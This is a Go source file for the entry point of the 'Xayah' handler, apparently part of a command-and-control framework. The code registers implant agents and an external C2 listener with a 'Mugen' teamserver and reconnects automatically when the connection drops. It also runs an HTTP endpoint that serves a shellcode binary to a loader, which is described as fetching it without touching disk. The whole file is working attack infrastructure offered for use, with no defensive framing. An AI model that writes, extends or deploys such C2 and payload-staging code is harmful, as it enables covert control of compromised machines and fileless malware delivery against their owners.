// main.go: Xayah handler entry point
//
// Usage:
//
//	xayah-handler -host 127.0.0.1:40056 -path service-xayah -pass password
//	xayah-handler -host 127.0.0.1:40056 -path service-xayah -pass password -debug
//	xayah-handler ... -payload /path/to/Xayah.x64.bin -payload-addr :8443
package main

import (
	"flag"
	"fmt"
	"net/http"
	"os"
	"os/signal"
	"path/filepath"
	"strings"
	"syscall"
	"time"

	"xayah-handler/internal/logger"
	"xayah-handler/internal/mugen"
)

func main() {
	// ---------------------------------------------------------------- //
	// CLI flags                                                         //
	// ---------------------------------------------------------------- //

	host        := flag.String("host",         "127.0.0.1:40056",  "Mugen teamserver address (host:port)")
	path        := flag.String("path",         "service-websocket-endpoint", "WebSocket service path")
	password    := flag.String("pass",         "",                 "Mugen service password (required)")
	extName     := flag.String("ext-name",     "xayah-ext",        "External C2 listener name (Mugen)")
	extEndpoint := flag.String("ext-endpoint", "xayah",            "HTTP path segment for agent callbacks (/xayah)")
	noExtC2     := flag.Bool("no-ext-c2",      false,              "Do not register External listener on teamserver")
	debug       := flag.Bool("debug",          false,              "Enable DEBUG logs")
	payloadFile := flag.String("payload",      "",                 "Path to Xayah.x64.bin to serve via /payload")
	payloadAddr := flag.String("payload-addr", ":8443",            "Listen address for the payload HTTP server")
	flag.Parse()

	if *password == "" {
		logger.Error("password is required (-pass)")
		flag.Usage()
		os.Exit(1)
	}

	if *debug {
		logger.SetLevel(logger.LevelDebug)
	} else {
		logger.SetLevel(logger.LevelInfo)
	}

	logger.Info("Xayah Handler v%s starting", xayahVersion)
	logger.Info("Teamserver: wss://%s/%s", *host, *path)

	// ---------------------------------------------------------------- //
	// Optional payload HTTP server (used by the real loader)           //
	// ---------------------------------------------------------------- //
	if *payloadFile != "" {
		startPayloadServer(*payloadAddr, *payloadFile)
	}

	// ---------------------------------------------------------------- //
	// Mugen client                                                      //
	// ---------------------------------------------------------------- //

	client := mugen.NewClient(*host, *path, *password)

	// ---------------------------------------------------------------- //
	// Connection with retries                                           //
	// ---------------------------------------------------------------- //

	const maxAttempts = 5
	var connectErr error

	for attempt := 1; attempt <= maxAttempts; attempt++ {
		connectErr = client.Connect()
		if connectErr == nil {
			break
		}
		logger.Warn("connection failed (attempt %d/%d): %v", attempt, maxAttempts, connectErr)
		if attempt < maxAttempts {
			time.Sleep(time.Duration(attempt*2) * time.Second)
		}
	}
	if connectErr != nil {
		logger.Error("could not connect: %v", connectErr)
		os.Exit(1)
	}

	// ---------------------------------------------------------------- //
	// Register Xayah agent definition                                  //
	// ---------------------------------------------------------------- //

	agentDef := newXayahAgent(client)
	if err := client.RegisterAgentDef(agentDef); err != nil {
		logger.Error("agent registration failed: %v", err)
		client.Close()
		os.Exit(1)
	}

	if !*noExtC2 {
		if err := client.EnsureExternalListener(*extName, *extEndpoint); err != nil {
			if strings.Contains(strings.ToLower(err.Error()), "already exist") {
				logger.Info("External listener %q already registered on teamserver", *extName)
			} else {
				logger.Error("external listener %q: %v", *extName, err)
				client.Close()
				os.Exit(1)
			}
		} else {
			logger.Info("External listener %q -> POST /%s on teamserver TLS port", *extName, *extEndpoint)
		}
	}

	// ---------------------------------------------------------------- //
	// Signal handling                                                   //
	// ---------------------------------------------------------------- //

	sigCh := make(chan os.Signal, 1)
	signal.Notify(sigCh, syscall.SIGTERM, syscall.SIGINT)

	go func() {
		sig := <-sigCh
		logger.Info("signal received: %v: shutting down...", sig)
		client.Close()
	}()

	// ---------------------------------------------------------------- //
	// Main loop                                                         //
	// ---------------------------------------------------------------- //

	logger.Info("Xayah Handler active. Waiting for agents...")

	for {
		if err := client.Run(); err != nil {
			logger.Warn("main loop exited: %v — reconnecting in 3s", err)
			client.Close()
			time.Sleep(3 * time.Second)
			if err := client.Connect(); err != nil {
				logger.Error("reconnect failed: %v", err)
				break
			}
			if err := client.RegisterAgentDef(agentDef); err != nil {
				logger.Error("re-register agent def: %v", err)
				break
			}
			if !*noExtC2 {
				if err := client.EnsureExternalListener(*extName, *extEndpoint); err != nil {
					if !strings.Contains(strings.ToLower(err.Error()), "already exist") {
						logger.Error("external listener on reconnect: %v", err)
						break
					}
				}
			}
			logger.Info("reconnected — waiting for agents...")
			continue
		}
		break
	}

	logger.Info("Xayah Handler stopped.")
}

// -------------------------------------------------------------------- //
// Payload delivery server                                               //
//                                                                       //
// The XayahLoader contacts GET /payload over HTTPS to retrieve the      //
// shellcode without ever touching disk.                                  //
// -------------------------------------------------------------------- //

func startPayloadServer(addr, binPath string) {
	abs, err := filepath.Abs(binPath)
	if err != nil || abs == "" {
		logger.Error("payload: cannot resolve path %q: %v", binPath, err)
		return
	}

	mux := http.NewServeMux()
	mux.HandleFunc("/payload", func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodGet {
			http.Error(w, "Method Not Allowed", http.StatusMethodNotAllowed)
			return
		}
		data, err := os.ReadFile(abs)
		if err != nil {
			logger.Error("payload: read %q: %v", abs, err)
			http.Error(w, "Internal Server Error", http.StatusInternalServerError)
			return
		}
		w.Header().Set("Content-Type", "application/octet-stream")
		w.Header().Set("Content-Length", fmt.Sprintf("%d", len(data)))
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write(data)
		logger.Info("payload: served %d bytes to %s", len(data), r.RemoteAddr)
	})

	go func() {
		logger.Info("payload server listening on %s (GET /payload)", addr)
		if err := http.ListenAndServe(addr, mux); err != nil {
			logger.Warn("payload server: %v", err)
		}
	}()
}
